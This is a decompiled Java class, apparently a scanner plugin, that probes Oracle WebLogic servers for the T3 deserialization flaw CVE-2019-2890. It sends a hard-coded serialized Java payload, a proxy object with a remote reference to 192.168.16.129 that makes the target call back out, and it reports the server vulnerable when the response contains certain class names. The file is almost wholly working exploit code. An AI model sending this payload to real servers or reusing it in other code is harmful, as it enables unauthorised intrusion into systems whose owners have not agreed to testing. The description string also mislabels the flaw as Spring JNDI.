/*
 * Decompiled with CFR 0.152.
 */
import com.artplugin.T3Protocol;
import java.net.URL;

public class CVE_2019_2890 {
    private String name = "weblogic T3\u53cd\u5e8f\u5217\u5316(CVE-2019-2890)";
    private String descript = "spring JDNI\u53cd\u5e8f\u5217\u5316\u6ce8\u5165\u7ed5\u8fc7\u9ed1\u540d\u5355\u9650\u5236\u3002";
    private String code = "CVE-2019-2890";

    public String Check(String string) throws Exception {
        String string2 = "aced0005737d00000001001d6a6176612e726d692e61637469766174696f6e2e416374697661746f72787200176a6176612e6c616e672e7265666c6563742e50726f7879e127da20cc1043cb0200014c0001687400254c6a6176612f6c616e672f7265666c6563742f496e766f636174696f6e48616e646c65723b78707372002d6a6176612e726d692e7365727665722e52656d6f74654f626a656374496e766f636174696f6e48616e646c657200000000000000020200007872001c6a6176612e726d692e7365727665722e52656d6f74654f626a656374d361b4910c61331e03000078707737000a556e6963617374526566000e3139322e3136382e31362e31323900001b590000000001eea90b00000000000000000000000000000078";
        String[] stringArray = new String[]{"weblogic.jms.common.StreamMessageImpl", "org.apache.commons.collections.functors.InvokerTransformer", "$Proxy", "weblogic.rjvm.ClassTableEntry"};
        URL uRL = new URL(string);
        String string3 = T3Protocol.sendPayload((String)uRL.getHost(), (int)uRL.getPort(), (String)string2, (int)3000);
        for (String string4 : stringArray) {
            if (!string3.contains(string4)) continue;
            return "\u5b58\u5728" + this.name;
        }
        return "\u672a\u53d1\u73b0" + this.name;
    }

    public String Verify(String target, String callbackDomain) throws Exception {
        return com.artplugin.T3Verify.verify(target, callbackDomain, this.name, new String[]{"10.3.6.0", "12.1.3.0", "12.2.1.3"});
    }

    public static void main(String[] stringArray) throws Exception {
        CVE_2019_2890 cVE_2019_2890 = new CVE_2019_2890();
        String string = cVE_2019_2890.Check("http://127.0.0.1:7001");
        System.out.println(string);
    }
}
